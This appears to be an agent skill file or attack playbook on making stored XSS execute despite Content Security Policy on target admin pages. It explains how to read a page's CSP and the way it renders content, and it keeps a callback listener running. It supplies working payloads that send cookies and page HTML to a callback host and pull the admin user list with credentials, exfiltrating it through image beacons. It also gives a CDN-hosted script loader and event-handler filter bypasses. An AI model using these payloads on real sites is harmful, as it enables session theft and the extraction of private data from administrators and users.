---
name: csp-aware-xss-delivery
aliases: ["XSS打了没回显", "是不是CSP挡住了", "弹窗出不来先看CSP", "外带数据被拦了"]
description: Use when XSS gets zero callbacks. Check CSP and renderer.
---

# CSP-aware XSS delivery

Zero callbacks do not prove "no XSS". In practice the payload is stored, the admin page renders it, and the browser silently refuses to execute it. Two gates decide everything: the sink page's CSP and the rendering mechanism. Check both **before** planting, and re-check after any zero-callback round instead of planting more variants.

## Gate 0 — is the receiver actually alive
- Test from a public vantage, not localhost: `curl -sk https://<callback-host>/s` must return 200 and the expected JS.
- Run it under a pidfile + append-only log; a dead listener looks exactly like "no execution". Host reboot is the usual killer.
- "Stored" (the API echoes the payload back) is NOT "executed". Only a callback log entry proves execution.

## Gate 1 — read the CSP of the page that renders the field
Use the rendering page, not the login page. Different tenants/brands on one codebase often ship different CSPs.
```
curl -sk -D - https://target/admin/<page> -o /dev/null | grep -i content-security-policy
```
Decode into capabilities:

| Directive | Consequence |
|---|---|
| `script-src 'self'` | external `<script src>` is dead — no exceptions |
| `'unsafe-inline'`, no nonce/hash | inline `<script>…</script>` executes |
| nonce/hash present | `unsafe-inline` is ignored; inline dead too |
| CDN whitelisted (e.g. `cdn.jsdelivr.net`) | host JS at `https://cdn.jsdelivr.net/gh/<user>/<repo>@<ref>/p.js` |
| `img-src https:` / `*` | image beacon works (`new Image().src=…`) — exfil only, cannot read responses |
| `connect-src 'self'` | fetch/XHR same-origin only; you can still call admin APIs and exfil results via `<img>` |
| `form-action` absent | auto-submitting `<form action=//attacker>` is allowed |
| `frame-ancestors 'self'` | no clickjacking |

If script-src allows neither inline nor a usable CDN, XSS is beacon-only (img/form) — stop trying script tags.

## Gate 2 — will `<script>` execute in this renderer
- Server-side template (PHP/ThinkPHP/Blade/JSP) → inline `<script>` executes.
- Client-side grid/table (`innerHTML`, Layui table, Element table) → `<script>` inserted via innerHTML **never executes** (HTML5 spec). Event handlers only.
- If the grid escapes values (Layui `escape:true` / text template), XSS is dead. Stop re-planting the same field and pivot; do not burn rounds.

Quick discriminator: read the value back from the API. Raw echo only proves storage. If the page is a grid and the framework escapes by default, assume dead until a callback says otherwise.

## Payload templates
Inline beacon (CSP: unsafe-inline + img https):
```html
<script>new Image().src="https://CB/b?u="+encodeURIComponent(location.href)+"&c="+encodeURIComponent(document.cookie)+"&h="+encodeURIComponent(document.documentElement.outerHTML.slice(0,1200))</script>
```
Same-origin data pull + img exfil (CSP: connect-src self + img https):
```html
<script>(function(){fetch('/admin/user/index?page=1&limit=100',{credentials:'include'}).then(r=>r.text()).then(t=>{for(var i=0;i<t.length;i+=1500){new Image().src="https://CB/b?d="+encodeURIComponent(t.substr(i,1500))}})})()</script>
```
CDN loader (CSP whitelists jsdelivr, inline blocked):
```html
<script src=//cdn.jsdelivr.net/gh/USER/REPO@main/p.js></script>
```
innerHTML + filtered `onerror/onload` fallbacks: `<details open ontoggle=…>`, `<input autofocus onfocus=…>`, `onanimationstart`, `<iframe srcdoc="&lt;script&gt;…&lt;/script&gt;">` (srcdoc inherits CSP; inline still needs unsafe-inline).

## Pitfalls
- Planting external `<script src>` against `script-src 'self'` — the classic wasted round.
- Assuming the login page CSP equals the dashboard CSP.
- Counting 提交成功 or an API echo as execution.
- Leaving the listener dead across a reboot; watchdog + pidfile + public self-test.
- Per-field filters differ: `//host` protocol-relative often slips past `https://` string blocks; event-handler keywords are filtered in some fields and not others.

## References
